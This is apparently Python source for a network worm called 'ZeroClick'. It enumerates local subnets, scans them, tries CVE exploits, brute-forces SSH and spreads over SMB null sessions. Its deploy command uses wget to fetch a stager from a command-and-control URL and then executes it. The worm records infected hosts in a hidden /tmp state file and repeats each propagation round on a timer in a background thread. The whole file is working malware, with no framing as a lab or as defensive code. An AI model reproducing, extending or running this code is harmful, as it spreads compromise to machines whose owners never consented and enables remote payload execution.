import asyncio, threading, time, os, json, ipaddress, socket, sys
from . import fast_engine, smart_engine, spread_engine, sysinfo


class ZeroClick:
    def __init__(self, agent_id, payload_path=None, interval=300,
                 state_file="/tmp/.syshelper.worm.json", c2_url=""):
        self.agent_id = agent_id
        self.payload_path = payload_path or os.path.abspath(sys.argv[0])
        self.interval = interval
        self.state_file = state_file
        self.c2_url = c2_url
        self.stop = threading.Event()
        self.scanner = smart_engine.SmartEngine()
        self.visited = self._load_state()
        self.stats = {"scanned": 0, "hits": 0, "verified": 0}

    def _load_state(self):
        try:
            return set(json.load(open(self.state_file)))
        except Exception:
            return set()

    def _save_state(self):
        try:
            with open(self.state_file, "w") as f:
                json.dump(sorted(self.visited), f)
        except Exception:
            pass

    def _deploy_cmd(self):
        if not self.c2_url:
            return "id"
        return ("wget -q {c2}/stager -O /tmp/.x && chmod +x /tmp/.x && "
                "/tmp/.x").format(c2=self.c2_url)

    def _local_subnets(self):
        subnets = []
        try:
            ip = sysinfo.get_local_ip()
            if ip and not ip.startswith("127."):
                subnets.append(".".join(ip.split(".")[:3]) + ".0/24")
        except Exception:
            pass
        try:
            with open("/proc/net/route") as f:
                lines = f.readlines()[1:]
            for line in lines:
                parts = line.split()
                if parts[1] == "00000000":
                    continue
                try:
                    net = socket.inet_ntoa(bytes.fromhex(parts[1])[::-1])
                    mask = socket.inet_ntoa(bytes.fromhex(parts[7])[::-1])
                    if mask in ("0.0.0.0", "255.255.255.255"):
                        continue
                    subnets.append(str(ipaddress.ip_network(
                        f"{net}/{mask}", strict=False)))
                except Exception:
                    continue
        except Exception:
            pass
        return list(dict.fromkeys(subnets))

    def _exploit_host(self, findings):
        deployed = []
        cmd = self._deploy_cmd()
        for f in findings:
            ip = f["ip"]
            if ip in self.visited:
                continue
            self.visited.add(ip)
            self.stats["scanned"] += 1

            for cve in f.get("cves") or []:
                t = cve["template"]
                port = f["port"]
                r = self.scanner.try_exploit(
                    f, self.payload_path, deploy_cmd=cmd)
                if not r:
                    continue
                if isinstance(r, dict):
                    if r.get("error"):
                        continue
                    v = r.get("verified")
                    if v is False:
                        continue
                    if v is True:
                        self.stats["verified"] += 1
                deployed.append({"ip": ip, "port": port, "template": t,
                                 "result": str(r)[:200]})
                self.stats["hits"] += 1
                break

            if any(p == 22 for p in [f["port"]]):
                r = spread_engine.ssh_spread(
                    ip, 22, payload_path=self.payload_path)
                if r.get("hits"):
                    deployed.append({"ip": ip, "port": 22,
                                     "template": "ssh_brute",
                                     "hits": r["hits"]})
                    self.stats["hits"] += 1
                    self.stats["verified"] += 1

            if any(p == 445 for p in [f["port"]]):
                r = spread_engine.smb_spread(
                    ip, payload_path=self.payload_path)
                if r.get("shares_written"):
                    deployed.append({"ip": ip, "port": 445,
                                     "template": "smb_null",
                                     "shares": r["shares_written"]})
                    self.stats["hits"] += 1
                    self.stats["verified"] += 1
        return deployed

    def propagate_once(self):
        cidrs = self._local_subnets()
        results = []
        for cidr in cidrs:
            try:
                findings = asyncio.run(self.scanner.scan_network(cidr))
                results.extend(self._exploit_host(findings))
            except Exception as e:
                results.append({"cidr": cidr, "error": str(e)})
        self._save_state()
        return {"round": results, "stats": self.stats}

    def run(self):
        while not self.stop.is_set():
            try:
                self.propagate_once()
            except Exception:
                pass
            self.stop.wait(self.interval)

    def start(self):
        t = threading.Thread(target=self.run, daemon=True)
        t.start()
        return t

    def close(self):
        self.stop.set()
        self.scanner.close()
